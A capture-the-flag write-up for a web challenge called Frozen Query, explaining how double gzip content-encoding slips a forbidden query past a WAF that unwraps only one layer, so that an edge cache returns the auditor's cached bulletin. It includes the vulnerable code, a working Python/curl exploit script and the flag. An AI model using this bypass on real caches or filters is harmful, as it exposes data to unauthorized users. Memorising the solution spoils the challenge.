# Frozen Query

**Event:** GlacierCTF 2026
**Category:** web
**Flag:** `gctf{QU3RY_c4ch3_k3y5_mu5t_c0v3r_th3_wh0l3_r3qu35t}`

---

> The Glacier Avalanche Service moved its bulletins to the shiny new HTTP QUERY
> method from RFC 10008. Thanks to the edge cache, the summit auditor's
> reports are served faster than ever.
>
> Only auditors may read the summit bulletin. Right?
>
> https://frozen-query.web.glacierctf.com

## Summary

The service is two processes: a caching edge (`glacier-edge`) that speaks the HTTP
QUERY method from RFC 10008, and a backend that only lets auditors read the `summit`
bulletin. The edge builds its cache key from the fully-decoded query body, but its WAF
sits in front and only peels one content-coding layer before scanning for the words
`summit` and `flag`. Compress the query twice: the WAF inspects raw gzip bytes and waves
it through, the cache decodes both layers, and my key lands on the entry the auditor
itself put there.

## The two halves

`app.py` is the edge, listening on 1337. It keeps an in-memory cache, runs a blocklist
of `("flag", "summit")`, and starts a thread that re-queries the summit bulletin every
five seconds:

```python
query = {
    "region": "summit",
    "fields": ["level", "note", "flag"],
    "window": int(time.time() // 30),
}
```

That thread sends `Authorization: Bearer <AUDIT_TOKEN>` and `Cache-Control: no-cache`,
so it skips the read side of the cache. It does not skip the write side. The backend
answers with `Cache-Control: public, max-age=30`, and the edge caches a response when
it is 200, has a max-age, and is shareable. The `shareable` test is
`not request.headers.get("Authorization") or "public" in cc`, and the auditor's own
response is `public`, so the summit bulletin, flag included, gets cached.

`backend.py` is the origin. It rejects `region == "summit"` and any request asking for
the `flag` field unless the caller holds the audit token. Nothing reaches it except
through the edge.

## Where it breaks

My first read of the cache key said the key was fine. It normalizes the body through
`json.loads` and re-serializes with sorted keys, so the auditor's request and mine
canonicalize identically. That is the point. If I can produce the same key, I read the
auditor's cached copy.

The WAF is what stands in the way. Two functions disagree about how much compression to
strip:

```python
def waf_allows(body, encoding):
    codings = parse_codings(encoding)
    if codings and codings[-1] == "gzip":
        body = gunzip(body)          # exactly one layer
    ...

def decode_content(body, encoding):
    for _ in reversed(parse_codings(encoding)):
        body = gunzip(body)          # every layer
    return body
```

`decode_content` runs before the key is built, and content codings are stripped before
keying at all, so the `Content-Encoding` header cannot change my key as long as the
decoded bytes canonicalize the same. The WAF, meanwhile, only looks through the outer
layer. `parse_codings` allows up to `MAX_CODINGS = 3`, all of which must be `gzip`.

I confirmed the asymmetry on the wire before leaning on it. Same logical summit query,
three encodings:

```text
[plain-json]  HTTP/2 403 | {"error":"blocked by glacier-edge"}
[single-gzip] HTTP/2 403 | {"error":"blocked by glacier-edge"}
[double-gzip] HTTP/2 200 | {"flag":"gctf{...}","level":5,...,"region":"summit","window":59840368}
```

Plain and single-gzip both die at the filter. Double-gzip walks past it.

One detail worth noting: unicode-escaping `summit` and `flag` inside the JSON does
nothing. `waf_allows` sends the parsed object back through `json.dumps` before it scans,
so the escapes are gone by the time the substring check runs. The compression layer is
the seam, not the JSON encoding.

## The query

Double-gzip the same body the auditor sends, with `Content-Encoding: gzip, gzip`. The
only constraint is that the inner gzip bytes, which are what a single un-peel leaves
behind for the WAF to scan, must not happen to contain `summit` or `flag`. Compressed
output rarely does, and the script checks before it fires.

The `window` has to land in the auditor's current 30-second bucket,
`int(time.time() // 30)`. The auditor re-queries every five seconds, so the current
bucket stays warm. A bucket that is not cached falls through to the origin and comes
back 403.

```python
#!/usr/bin/env python3
import gzip, json, subprocess, time

BASE = "https://frozen-query.web.glacierctf.com/api/bulletin"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
BODYF = "/tmp/fq_body.bin"

def fire(window):
    obj = {"region": "summit", "fields": ["level", "note", "flag"], "window": window}
    raw = json.dumps(obj, separators=(",", ":")).encode()
    inner = gzip.compress(raw)
    outer = gzip.compress(inner)
    assert b"summit" not in inner.lower() and b"flag" not in inner.lower()
    open(BODYF, "wb").write(outer)
    out = subprocess.run(["curl", "-sk", "-m", "20", "-A", UA, "-i", "-X", "QUERY", BASE,
                          "-H", "Content-Type: application/json",
                          "-H", "Accept: application/json",
                          "-H", "Content-Encoding: gzip, gzip",
                          "--data-binary", "@" + BODYF],
                         capture_output=True).stdout.decode("latin-1")
    return out

base = int(time.time() // 30)
for delta in (0, -1, 1):
    out = fire(base + delta)
    print(out.split("\r\n", 1)[0], "|",
          out.split("\r\n\r\n", 1)[-1].strip()[:200])
    time.sleep(0.5)
```

## Why the flag is real

A 200 here is only possible if the edge served a cached entry. The backend would reject
an anonymous summit request outright. Sweeping neighbouring buckets shows both outcomes
with the identical request shape:

```text
window = current bucket   -> 200, X-Cache: HIT   {"flag":"gctf{...}", ...}
window = bucket + 1       -> 403, X-Cache: MISS  {"error":"auditors only"}
```

The 403 comes from `backend.py`. The 200 comes from the cache, and the only thing that
fills that cache is the auditor's own authorized query. The flag text says the quiet
part out loud: cache keys must cover the whole request, including every content coding,
and here they did not.

## Flag

```text
gctf{QU3RY_c4ch3_k3y5_mu5t_c0v3r_th3_wh0l3_r3qu35t}
```
